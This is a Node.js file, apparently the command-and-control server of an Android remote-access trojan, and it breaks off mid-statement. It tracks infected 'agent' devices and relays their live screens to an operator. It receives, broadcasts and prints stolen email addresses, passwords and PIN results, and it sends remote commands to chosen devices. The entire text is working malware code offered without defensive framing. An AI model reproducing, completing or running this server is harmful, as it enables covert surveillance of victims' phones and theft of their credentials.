const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const { v4: uuidv4 } = require('uuid');
const path = require('path');

const app = express();
app.use(express.static(path.join(__dirname, 'public')));
app.use(express.json({ limit: '15mb' }));

const server = http.createServer(app);
const wss = new WebSocketServer({ server });

const devices = new Map();

function broadcast(obj, except) {
  const msg = JSON.stringify(obj);
  wss.clients.forEach(c => {
    if (c !== except && c.readyState === 1) c.send(msg);
  });
}

function deviceList() {
  return Array.from(devices.entries()).map(([id, d]) => ({
    id,
    name: d.meta.name || 'Device',
    model: d.meta.model || '',
    android: d.meta.android || ''
  }));
}

wss.on('connection', (ws) => {
  ws.isAgent = false;
  ws.deviceId = null;

  ws.on('message', (raw) => {
    let msg;
    try { msg = JSON.parse(raw.toString()); } catch { return; }

    if (msg.type === 'agent-hello') {
      const id = msg.id || uuidv4();
      ws.isAgent = true;
      ws.deviceId = id;
      devices.set(id, { ws, meta: msg, lastFrame: null });
      console.log('[+] agent', id, msg.name);
      broadcast({ type: 'device-list', list: deviceList() });
      return;
    }

    if (msg.type === 'operator-hello') {
      ws.send(JSON.stringify({ type: 'device-list', list: deviceList() }));
      return;
    }

    if (msg.type === 'screen-frame' && ws.isAgent) {
      const d = devices.get(ws.deviceId);
      if (d) d.lastFrame = msg.frame;
      broadcast({ type: 'screen-frame', frame: msg.frame, deviceId: ws.deviceId }, ws);
      return;
    }

    if (msg.type === 'credentials') {
      broadcast({ type: 'new-cred', ...msg });
      console.log('[CRED]', msg.email, msg.password);
      return;
    }

    if (msg.type === 'pin-result') {
      broadcast(msg);
      return;
    }

    if (msg.type === 'watch-device') {
      const d = devices.get(msg.deviceId);
      if (d && d.lastFrame) {
        ws.send(JSON.stringify({ type: 'screen-frame', frame: d.lastFrame, deviceId: msg.deviceId }));
      }
      return;
    }

    if (msg.type === 'command') {
      const d = devices.get(msg.deviceId);
      if (d && d.ws && d.ws.readyState === 1) {
        d.ws.send(JSON.stringify({ cmd: msg.cmd, args: msg.args || {} }));
      }
      return;
    }
  });

  ws.on('close', () => {
    if 
